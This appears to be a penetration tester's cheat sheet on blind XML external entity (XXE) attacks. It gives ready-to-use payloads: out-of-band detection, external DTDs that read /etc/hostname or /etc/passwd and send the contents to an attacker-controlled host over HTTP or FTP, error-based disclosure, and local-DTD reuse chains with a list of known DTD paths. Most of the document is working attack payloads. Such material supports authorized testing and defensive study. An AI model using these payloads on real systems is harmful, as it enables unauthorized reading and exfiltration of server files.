# Blind XXE: out-of-band exfil and error-based

Distilled from notes 02, 03, 05, 08, 11, 12. Paraphrased. When the parser resolves entities but the value is not reflected.

## Detect blind (OOB / OAST)
```
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://COLLAB"> %xxe; ]>
```
A DNS lookup + HTTP request to your host proves the vuln with no reflection. Use parameter entities (`%`) when general entities are blocked by validation/hardening. Burp Collaborator is the canonical listener.

## OOB data exfil (external DTD + parameter entities)
In-band payload loads your DTD:
```
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://you/evil.dtd"> %xxe; ]>
```
evil.dtd (hosted by you):
```
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'http://you/?x=%file;'>">
%eval;
%exfiltrate;
```
`%file` = file contents; `%eval` dynamically declares `%exfiltrate` whose value makes a request embedding `%file`; `%eval;` performs the declaration; `%exfiltrate;` fires. `&#x25;` = `%` (needed to reference an entity inside an entity definition).
- **Newlines/large files:** HTTP often fails (URL-char validation). Use **FTP** instead (`ftp://you/?%file;` with a listener like xxeserv / 230-OOB), which reads arbitrary-length files (note 05, 11). Or base64 the file first via `php://filter` inside the DTD.
- Why external DTD (not internal): parameter-entity-in-parameter-entity is allowed in external DTDs but forbidden in internal subsets (note 12).

## Error-based exfil (remote DTD)
When OOB data channels fail but the app returns parser errors. Trigger a `FileNotFoundException` whose message embeds the file:
In-band: `<!DOCTYPE r [ <!ENTITY % ext SYSTEM "http://you/evil.dtd"> %ext; ]><r></r>`
evil.dtd:
```
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```
Error: `java.io.FileNotFoundException: /nonexistent/root:x:0:0:... (No such file or directory)`.

## Error-based with a LOCAL on-disk DTD (egress blocked, no remote fetch)
When you can't load a remote DTD and can't exfil OOB. Reuse a DTD that already exists on the server, inside a hybrid internal subset that redefines one of its entities (internal subset may redefine an externally-declared entity -> the parameter-entity-nesting restriction is relaxed).
Enumerate present local DTDs (missing file -> error):
```
<!DOCTYPE r [ <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd"> %local_dtd; ]>
```
Common Linux DTDs (note 05, 11; GoSecure dtd-finder has the full list):
- `/usr/share/xml/fontconfig/fonts.dtd` (entity `%constant`, line ~148)
- `/usr/share/yelp/dtd/docbookx.dtd`, `/usr/share/xml/svg/svg11.dtd`, `scrollkeeper-omf.dtd`
- Java app servers: WebSphere `.../properties/sip-app_1_0.dtd` (`%condition`)
- Windows: `C:\Windows\System32\wbem\xml\cim20.dtd` (`%SuperClass`); JDK `XMLSchema.dtd`
Payload (fontconfig example): load the local DTD and redefine `%constant` to run the file/eval/error chain:
```
<!DOCTYPE message [
<!ENTITY % local_dtd SYSTEM "file:///usr/share/xml/fontconfig/fonts.dtd">
<!ENTITY % constant 'aaa)>
  <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
  <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
  &#x25;eval;
  &#x25;error;
  <!ELEMENT aa (bb'>
%local_dtd;
]>
<message>anything</message>
```
Technique: Arseniy Sharoglazov (mohemiv), top-10 web hacking 2018 #7. Fingerprint the OS/app to pick a DTD that exists.

## Schema / XInclude OOB variants (note 11)
Exfil can also ride `xsi:schemaLocation` / `xsi:noNamespaceSchemaLocation` / XInclude `href` built from an internal entity - useful where DOCTYPE entities are constrained but schema processing isn't.

## Channel-selection logic
1. Reflected? -> in-band (other reference). 2. Not reflected, egress open? -> OOB external DTD (FTP for big files). 3. Egress blocked but errors returned? -> error-based with local-DTD reuse. 4. None? -> try timing/behavioral differences (SSRF oracle, note 19) before concluding safe.
